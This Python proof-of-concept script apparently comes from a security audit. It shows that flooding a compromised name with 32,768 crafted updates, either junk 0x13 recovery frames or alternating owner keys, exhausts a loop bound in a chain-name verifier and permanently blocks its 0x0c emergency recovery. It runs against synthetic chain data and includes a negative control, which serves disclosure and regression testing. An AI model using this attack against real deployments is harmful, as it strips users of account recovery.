#!/usr/bin/env python3
"""PoC for P2-S3-01 (Class I — BLOCKER Second-Order Code Exploit):
`max_loop_iters = 32768` Exhaustion Defeats Both `FORK #3` (16,384-Entry Anti-Brick)
and `F-18` (16-Attempt `0x13` Cap), Permanently Bricking `0x0c` Emergency Recovery
at EXACT Default Verifier Settings (`max_automaton_steps = 1024`, `max_history_steps = 16384`,
Strict Draft 2020-12 Schema Validation ON!).

Proves BOTH Vectors LIVE against unmodified tools/seallink_verifier.py:
  - Vector A (Autonomous Origin — Junk `0x13` Flood): Compromised `B_1` broadcasts 32,768
    distinct-height junk `0x13` updates (valid `delay_blocks=144` + 1 dummy fee input,
    pointing to a nonexistent `b2_reg`, ZERO real `B_2` needed!) before `rec_spend_h`.
    Because L7876-7903 NEVER checks `_binding_history_over_cap(B_1)` and L8210 (`"rejected"`)
    NEVER increments `rebind_attempts_on_active` (`F-18` 16-attempt cap stays at `0`!),
    `for _iter in range(32768):` (L7796-7797) exhausts BEFORE reaching `rec_spend_h` ->
    permanently returns `ORIGIN_STATUS_INCOMPLETE`, bricking `0x0c` emergency recovery!
  - Vector B (Ward Origin — `emanc_hs` 2-Key Ping-Pong): Compromised `B_1` broadcasts 32,768
    distinct-height frameless `OP_NAME_UPDATE`s alternating `K_1 -> K_2 -> K_1 -> K_2 ...`
    (ZERO OP_RETURN frames and ZERO extra inputs!) before `rec_spend_h`.
    `_get_name_index` (L6938-6947) appends all 32,768 heights to `emanc_hs`, and L7816-7819
    schedules every single one -> exhausts `range(32768)` BEFORE `rec_spend_h` ->
    permanently returns `ORIGIN_STATUS_INCOMPLETE`, bricking `0x0c` emergency recovery!
  - Negative Control: With 16,385 updates (over the 16,384 cap, proving `FORK #3`),
    `0x0c` DOES rescue `B_1` cleanly onto `B_2`!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    Tier1Verifier,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-p2-s3-01:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-p2-s3-01:{label}".encode()).hex()


def _bh(h: int) -> str:
    return f"b0{h:062x}"


def main() -> None:
    tip_h = 750000
    base_h = 714000
    now = 1770000000
    blks = {_bh(h): h for h in range(base_h, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(base_h, tip_h + 1)}

    fk = _kp("funder")
    ftx = _h32("fund")
    ki_o, ki_cred = _kp("iss-o"), _kp("iss-cred")
    kb1, kb1_alt, kb2, k_bs, k_ss = _kp("b1"), _kp("b1-alt"), _kp("b2"), _kp("bs"), _kp("ss")
    kd, ka, kc, kg1_o = _kp("disp"), _kp("arb"), _kp("chal"), _kp("g1")
    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()
    iss_reg = {"txid": _h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}

    def _build_env(*, ward: bool) -> dict[str, Any]:
        ch: dict[str, Any] = {
            "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h),
            "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now, "clock_watermark": now - 100,
            "tip_median_time_past": now - 300, "credible_utc_interval": [now - 10, now + 10],
            "best_header_height": tip_h, "in_ibd": False, "txindex": True, "node_reachable": True,
            "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h)}, "end": {"height": tip_h, "hash": _bh(tip_h)}},
            "comparison_peers": [{"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True}, {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True}],
            "blocks": blks, "block_times": btimes, "names": {},
            "txs": {ftx: {"block_hash": _bh(base_h), "block_time": btimes[str(base_h)], "confirmed_height": base_h, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1_000_000}}}},
        }

        def w_in(ptx: str = ftx, pv: int = 0, ki: dict[str, Any] = fk) -> dict[str, Any]:
            return make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

        def add_tx(txid: str, h: int, outputs: dict[str, Any], inputs: list[dict[str, Any]] | None = None, opret: str | None = None) -> None:
            outs = copy.deepcopy(outputs)
            if opret is not None and "0" not in outs:
                outs["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
            ch["txs"][txid] = {"block_hash": _bh(h), "block_time": btimes[str(h)], "confirmed_height": h, "inputs": inputs if inputs is not None else [w_in()], "outputs": outs}

        def add_name(name: str, reg: dict[str, Any], pol: dict[str, Any], val: dict[str, Any], fh: int, uh: int) -> dict[str, Any]:
            rec = make_name_history(name, reg, pol, val, first_height=fh, update_height=uh, firstupdate_self_funded=True)
            for u in rec["updates"]:
                u["block_hash"] = _bh(u["confirmed_height"])
                u["block_time"] = btimes[str(u["confirmed_height"])]
            ch["names"][name] = rec
            return rec

        add_name("id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, base_h + 10, base_h + 20)
        bs, ss, ros, vac, rs = _h32(f"bs-{ward}"), _h32(f"ss-{ward}"), _h32(f"ros-{ward}"), _h32(f"vac-{ward}"), _h32(f"rs-{ward}")
        add_tx(bs, base_h + 50, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
        add_tx(ss, base_h + 50, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
        for t in (ros, vac, rs):
            add_tx(t, base_h + 50, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

        op_d: dict[str, Any] = {
            "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bs, "vout": 0},
            "claims": {"intended_name": "id/b1", "intended_owner_policy": kb1["owner_pol"]},
            "genesis": GENESIS, "issuer": iss_role_pin,
            "name_recovery": {"arbiter_pk": ka["pk33"], "delay_blocks": 144, "disposer_pk": kd["pk33"], "mode": "dual_party_delayed", "recovery_seal": {"script_policy": vac_pol, "txid": rs, "vout": 0}},
            "network": "main", "origin_class": "agent" if ward else "person", "request_sha256": _h32(f"req-{ward}"),
            "status_seal": {"script_policy": k_ss["owner_pol"], "txid": ss, "vout": 0}, "subject_initial_key": kb1["xonly"], "type": "seallink-origin/1",
        }
        if ward:
            q1 = {"den": 1, "min": 1, "num": 1}
            g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": {"txid": _h32("g1-fu"), "vout": 0}}
            op_d["guardian_policy"] = {
                "appointment_delay_blocks": 144, "arbiter_pk": ka["pk33"], "challenger_pk": kc["pk33"], "disposer_pk": kd["pk33"],
                "quorums": {"contract_assent": q1, "custody_change": q1, "effect_grant": q1, "routine_read": q1},
                "revision": 1, "revision_size": 1, "roster_seal": {"script_policy": vac_pol, "txid": ros, "vout": 0},
                "slots": [{"initial_guardian_commitment": sl.clause_commit(_h32("ds"), g1_pin), "slot": 1, "vacant_utxo": {"txid": vac, "vout": 0}}],
            }
        oenv = sl.sign_envelope(op_d, [ki_cred["sk"]])
        oid = sl.object_id(op_d)
        oatx = _h32(f"oatx-{ward}")
        add_tx(oatx, base_h + 100, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(oenv)).hex())
        b1_reg = {"txid": _h32(f"b1-fu-{ward}"), "vout": 0}
        b1_obj = {"binding_mode": "initial", "genesis": GENESIS, "name": "id/b1", "network": "main", "origin_id": oid, "owner_policy": kb1["owner_pol"], "registration": b1_reg, "seq": 1, "type": "seallink-name-binding/1"}
        btx = _h32(f"btx-{ward}")
        ch["txs"][bs]["outputs"]["0"]["spent_by_txid"] = btx
        add_tx(btx, base_h + 200, {}, inputs=[w_in(bs, 0, k_bs)], opret=sl.encode_opreturn(0x0c, sl.object_id(b1_obj), reg_txid_hex=b1_reg["txid"], reg_vout=0).hex())
        b1_rec = add_name("id/b1", b1_reg, kb1["owner_pol"], {"link": {"origin": oid}}, base_h + 150, base_h + 250)

        # Lawful 0x0c emergency recovery at h=749000 -> matures at 749144 onto clean B_2!
        b2_reg = {"txid": _h32(f"b2-fu-{ward}"), "vout": 0}
        b2_obj = {
            "binding_mode": "recovery", "genesis": GENESIS, "name": "id/b2", "network": "main",
            "next_recovery_policy": vac_pol, "next_recovery_vout": 1, "origin_id": oid,
            "owner_policy": kb2["owner_pol"], "registration": b2_reg, "seq": 2,
            "supersedes_binding_id": sl.object_id(b1_obj), "type": "seallink-name-binding/1",
        }
        add_name("id/b2", b2_reg, kb2["owner_pol"], {"link": {"origin": oid}}, 748900, 748950)
        rtx = _h32(f"rec-{ward}")
        ch["txs"][rs]["outputs"]["0"]["spent_by_txid"] = rtx
        add_tx(rtx, 749000, {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}}, inputs=[{"prev_txid": rs, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opret=sl.encode_opreturn(0x0c, sl.object_id(b2_obj), reg_txid_hex=b2_reg["txid"], reg_vout=0).hex())
        ob = {"name_binding": b1_obj, "name_binding_txid": btx, "origin": oenv, "origin_anchor_txid": oatx, "recovery_bindings": [b2_obj]}
        return {"ch": ch, "ob": ob, "b1_rec": b1_rec, "w_in": w_in}

    # Exact default verifier settings: max_automaton_steps=1024 (max_loop_iters=32768), max_history_steps=16384!
    v = Tier1Verifier(
        trusted_origin_issuer_pins=[iss_pin],
        enabled_modules=ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )
    assert v.max_automaton_steps == 1024 and v.max_history_steps == 16384

    # =========================================================================
    # NEGATIVE CONTROL: 16,385 updates (> 16,384 cap, < 32,768 loop bound) -> 0x0c rescues onto id/b2!
    # =========================================================================
    env_neg = _build_env(ward=True)
    upds_n = env_neg["b1_rec"]["updates"]
    out_k1 = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(kb1["p2wpkh_spk"]), name=b"id/b1", value=b"{}").hex()
    out_k2 = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(kb1_alt["p2wpkh_spk"]), name=b"id/b1", value=b"{}").hex()
    prev_tid, prev_pol = upds_n[-1]["txid"], kb1["owner_pol"]
    for i in range(16385):
        h_i = 715000 + i
        cur_pol = kb1_alt["owner_pol"] if (i % 2 == 0) else kb1["owner_pol"]
        cur_out = out_k2 if (i % 2 == 0) else out_k1
        tid = f"d0{i:062x}"
        upds_n.append({
            "block_hash": _bh(h_i), "block_time": btimes[str(h_i)], "confirmed_height": h_i,
            "op": "NAME_UPDATE", "output_script_hex": cur_out, "owner_policy": cur_pol,
            "prev_input": {"sighash_bytes": [0x01], "txid": prev_tid, "vout": 0, "witness_policy": prev_pol},
            "txid": tid, "vout": 0,
        })
        prev_tid, prev_pol = tid, cur_pol
    st_neg, err_neg = v.verify_origin_and_status(env_neg["ob"], ChainView(env_neg["ch"]))
    assert err_neg is None and st_neg is not None and st_neg["binding"]["name"] == "id/b2", (st_neg, err_neg)
    print("[PASS] Negative control: 16,385 SPK-flipping updates on ward B_1 (>16,384 cap, <32,768) -> 0x0c rescues onto id/b2")

    # =========================================================================
    # VECTOR B (Ward Origin BLOCKER): 32,768 distinct-height SPK-alternating updates (emanc_hs)
    # exhausts max_loop_iters=32768 BEFORE rec_spend_h=749000 -> ORIGIN_STATUS_INCOMPLETE!
    # =========================================================================
    for i in range(16385, 32768):
        h_i = 715000 + i
        cur_pol = kb1_alt["owner_pol"] if (i % 2 == 0) else kb1["owner_pol"]
        cur_out = out_k2 if (i % 2 == 0) else out_k1
        tid = f"d0{i:062x}"
        upds_n.append({
            "block_hash": _bh(h_i), "block_time": btimes[str(h_i)], "confirmed_height": h_i,
            "op": "NAME_UPDATE", "output_script_hex": cur_out, "owner_policy": cur_pol,
            "prev_input": {"sighash_bytes": [0x01], "txid": prev_tid, "vout": 0, "witness_policy": prev_pol},
            "txid": tid, "vout": 0,
        })
        prev_tid, prev_pol = tid, cur_pol
    st_wb, err_wb = v.verify_origin_and_status(env_neg["ob"], ChainView(env_neg["ch"]))
    assert st_wb is None and err_wb == "ORIGIN_STATUS_INCOMPLETE", (st_wb, err_wb)
    print(f"[EXPLOIT CONFIRMED — Vector B (Ward)] 32,768 SPK-alternating updates on B_1 (emanc_hs L6938-6947/L7816-7819) exhaust max_loop_iters=32768 BEFORE rec_spend_h=749000 -> {err_wb} (permanently bricks 0x0c recovery!)")

    # =========================================================================
    # VECTOR A (Autonomous Origin BLOCKER): 32,768 distinct-height junk 0x13 updates
    # (valid delay_blocks=144 + dummy extra input; rejected at L8210 so F-18 cap stays 0!)
    # exhaust max_loop_iters=32768 BEFORE rec_spend_h=749000 -> ORIGIN_STATUS_INCOMPLETE!
    # =========================================================================
    env_a = _build_env(ward=False)
    upds_a = env_a["b1_rec"]["updates"]
    absent_b2_tx = _h32("nonexistent-b2-reg")
    env_a["ch"]["absent_txids"] = [absent_b2_tx]
    f13_junk = sl.encode_opreturn(0x13, _h32("junk-cand"), b2_reg_txid_hex=absent_b2_tx, b2_reg_vout=0, delay_blocks=144).hex()
    dummy_in = env_a["w_in"](ftx, 0, fk)  # Plain wallet fee input (passes L7889 has_extra_in_s, rejected at L7574!)
    prev_tid_a = upds_a[-1]["txid"]
    txs_a = env_a["ch"]["txs"]
    for i in range(32768):
        h_i = 715000 + i
        tid = f"e1{i:062x}"
        upds_a.append({
            "block_hash": _bh(h_i), "block_time": btimes[str(h_i)], "confirmed_height": h_i,
            "op": "NAME_UPDATE", "opreturn_hex": f13_junk, "output_script_hex": out_k1,
            "owner_policy": kb1["owner_pol"],
            "prev_input": {"sighash_bytes": [0x01], "txid": prev_tid_a, "vout": 0, "witness_policy": kb1["owner_pol"]},
            "txid": tid, "vout": 0,
        })
        txs_a[tid] = {
            "block_hash": _bh(h_i), "block_time": btimes[str(h_i)], "confirmed_height": h_i,
            "inputs": [{"prev_txid": prev_tid_a, "prev_vout": 0, "script_sig_hex": "", "witness": [SIG_HEX, kb1["pk33"]]}, dummy_in],
            "outputs": {"0": {"script_pubkey_hex": f13_junk, "value_sat": 0}},
            "version": 0x7100,
        }
        prev_tid_a = tid
    st_ab, err_ab = v.verify_origin_and_status(env_a["ob"], ChainView(env_a["ch"]))
    assert st_ab is None and err_ab == "ORIGIN_STATUS_INCOMPLETE", (st_ab, err_ab)
    print(f"[EXPLOIT CONFIRMED — Vector A (Autonomous)] 32,768 junk 0x13 updates on B_1 (bypassing F-18 & FORK #3!) exhaust max_loop_iters=32768 BEFORE rec_spend_h=749000 -> {err_ab} (permanently bricks 0x0c recovery!)")
    print("ALL P2-S3-01 ASSERTIONS PASSED AT EXACT DEFAULT SETTINGS (Class I — BLOCKER).")


if __name__ == "__main__":
    main()
